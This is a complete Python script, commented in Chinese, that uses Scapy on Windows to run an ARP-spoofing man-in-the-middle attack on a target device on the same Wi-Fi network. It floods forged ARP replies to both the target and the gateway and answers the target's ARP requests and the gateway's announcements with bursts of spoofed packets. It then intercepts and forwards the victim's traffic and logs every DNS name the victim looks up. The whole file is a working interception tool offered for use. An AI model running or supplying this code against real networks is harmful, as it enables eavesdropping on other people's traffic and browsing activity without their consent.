#!/usr/bin/env python3
"""
ARP 高频压制 + 抢答 (ARP Flood + Race)

策略：
  1. 每 0.3 秒推送一次伪造 ARP（压制网关的 gratuitous ARP）
  2. 手机每次发 ARP 请求，立刻抢答 10 次
  3. 持续转发数据包

用法（管理员）: python arp_flood.py <目标IP> [秒数]
"""
import sys
import threading
import time

from scapy.all import ARP, Ether, IP, DNS, srp, sendp, sniff
from scapy.arch.windows import get_windows_if_list


def pick_wlan():
    for i in get_windows_if_list():
        d = i.get("description", "")
        if "WiFi" in d or "Wireless" in d:
            v4 = [x for x in i.get("ips", []) if ":" not in x and not x.startswith("169.254")]
            if v4:
                return f"\\Device\\NPF_{i['guid']}", d, i.get("mac", ""), v4[0]
    return None, None, None, None


def gateway(alias="WLAN"):
    import re
    import subprocess
    try:
        cmd = ('powershell -NoProfile -Command '
               '"(Get-NetIPConfiguration -InterfaceAlias \'%s\').'
               'IPv4DefaultGateway.NextHop"' % alias)
        o = subprocess.check_output(cmd, shell=True, timeout=15)
        for enc in ("utf-8", "gbk", "latin-1"):
            try:
                t = o.decode(enc)
                break
            except Exception:
                continue
        else:
            t = ""
        for ln in t.splitlines():
            ln = ln.strip()
            if re.match(r"^\d{1,3}(\.\d{1,3}){3}$", ln):
                return ln
    except Exception:
        pass
    return None


def resolve(npf, ip, tries=3):
    for _ in range(tries):
        ans, _u = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
                      iface=npf, timeout=2, verbose=0)
        for _s, r in ans:
            return r.hwsrc
        time.sleep(0.3)
    return None


def main():
    TARGET = sys.argv[1] if len(sys.argv) > 1 else None
    DUR = int(sys.argv[2]) if len(sys.argv) > 2 else 120
    if not TARGET:
        print("用法: python arp_flood.py <目标IP> [秒数]")
        return

    npf, desc, mymac, myip = pick_wlan()
    gw = gateway()
    print("=" * 68)
    print(f"  ARP 高频压制 + 抢答")
    print(f"  本机 {myip}  {mymac}")
    print(f"  网关 {gw}")
    print(f"  目标 {TARGET}")
    print("=" * 68)

    tmac = resolve(npf, TARGET)
    gmac = resolve(npf, gw)
    if not tmac or not gmac:
        print("[X] MAC 解析失败")
        return
    print(f"  目标MAC {tmac}")
    print(f"  网关MAC {gmac}")
    print()

    st = {"push": 0, "race": 0, "gw_adv": 0, "rx": 0, "fwd": 0,
          "dns": [], "bytes": 0}
    run = {"v": True}
    lk = threading.Lock()

    def handle(pkt):
        if not run["v"]:
            return
        try:
            if ARP in pkt:
                a = pkt[ARP]
                esrc = (pkt[Ether].src or "").lower() if Ether in pkt else ""

                # 手机请求 → 抢答 10 次
                if a.op == 1 and a.psrc == TARGET and a.pdst == gw:
                    for _ in range(10):
                        sendp(Ether(src=mymac, dst=tmac) /
                              ARP(op=2, psrc=gw, hwsrc=mymac, pdst=TARGET, hwdst=tmac),
                              iface=npf, verbose=0)
                    with lk:
                        st["race"] += 1
                    print(f"  [{time.strftime('%H:%M:%S')}] 手机请求 -> 抢答 x10")
                    return

                # 网关 gratuitous ARP（检测到竞争）
                if a.op == 2 and a.psrc == gw and (a.hwsrc or "").lower() == gmac.lower():
                    with lk:
                        st["gw_adv"] += 1
                    # 立刻反击
                    for _ in range(10):
                        sendp(Ether(src=mymac, dst=tmac) /
                              ARP(op=2, psrc=gw, hwsrc=mymac, pdst=TARGET, hwdst=tmac),
                              iface=npf, verbose=0)
                    print(f"  [{time.strftime('%H:%M:%S')}] 网关宣告 -> 反击 x10")
                return

            if IP not in pkt:
                return
            if (pkt[Ether].dst or "").lower() != mymac.lower():
                return

            with lk:
                st["rx"] += 1
                st["bytes"] += len(pkt)

            if DNS in pkt and pkt[DNS].qr == 0 and pkt[DNS].qd:
                try:
                    q = pkt[DNS].qd.qname.decode(errors="replace").rstrip(".")
                    with lk:
                        st["dns"].append(q)
                    print(f"  [{time.strftime('%H:%M:%S')}] DNS: {q}")
                except Exception:
                    pass

            if pkt[IP].src == TARGET:
                sendp(Ether(src=mymac, dst=gmac) / pkt[IP], iface=npf, verbose=0)
            elif pkt[IP].dst == TARGET:
                sendp(Ether(src=mymac, dst=tmac) / pkt[IP], iface=npf, verbose=0)
            else:
                return
            with lk:
                st["fwd"] += 1
        except Exception:
            pass

    def pusher():
        """每 0.3 秒推送，压制网关"""
        while run["v"]:
            try:
                p1 = Ether(src=mymac, dst=tmac) / ARP(
                    op=2, psrc=gw, hwsrc=mymac, pdst=TARGET, hwdst=tmac)
                p2 = Ether(src=mymac, dst=gmac) / ARP(
                    op=2, psrc=TARGET, hwsrc=mymac, pdst=gw, hwdst=gmac)
                sendp([p1, p2], iface=npf, verbose=0)
                with lk:
                    st["push"] += 2
            except Exception:
                pass
            time.sleep(0.3)

    def sniffer():
        try:
            sniff(iface=npf, prn=handle, store=False,
                  filter="arp or host " + TARGET, timeout=DUR + 3)
        except Exception as e:
            print("[sniff err]", e)

    threading.Thread(target=pusher, daemon=True).start()
    threading.Thread(target=sniffer, daemon=True).start()

    print(f"[+] 高频压制启动，{DUR} 秒")
    print("    >>> 手机现在去跑测速 (speedtest.cn) 或者播放视频 <<<")
    print()

    for i in range(DUR):
        time.sleep(1)
        if i % 5 == 0:
            with lk:
                print(f"  [{i+1:03d}s] 推送={st['push']:<4} 抢答={st['race']:<2} "
                      f"网关宣告={st['gw_adv']:<2} 捕获={st['rx']:<4} "
                      f"转发={st['fwd']:<4} DNS={len(st['dns'])}")

    run["v"] = False
    time.sleep(1)

    print()
    print("=" * 68)
    with lk:
        print(f"  推送次数     {st['push']}")
        print(f"  抢答次数     {st['race']}")
        print(f"  网关宣告     {st['gw_adv']}   (网关尝试夺回的次数)")
        print(f"  捕获数据包   {st['rx']}")
        print(f"  转发数据包   {st['fwd']}")
        print(f"  流量         {st['bytes']/1024:.1f} KB")
        print(f"  DNS 记录     {len(st['dns'])}")
        if st["dns"]:
            print("  DNS 明细:")
            for q in st["dns"][:25]:
                print(f"    {q}")
    print("=" * 68)

    print("\n[恢复 ARP]")
    r1 = Ether(src=gmac, dst=tmac) / ARP(op=2, psrc=gw, hwsrc=gmac, pdst=TARGET, hwdst=tmac)
    r2 = Ether(src=tmac, dst=gmac) / ARP(op=2, psrc=TARGET, hwsrc=tmac, pdst=gw, hwdst=gmac)
    for _ in range(5):
        sendp([r1, r2], iface=npf, verbose=0)
        time.sleep(0.25)
    print("[OK]")


if __name__ == "__main__":
    main()
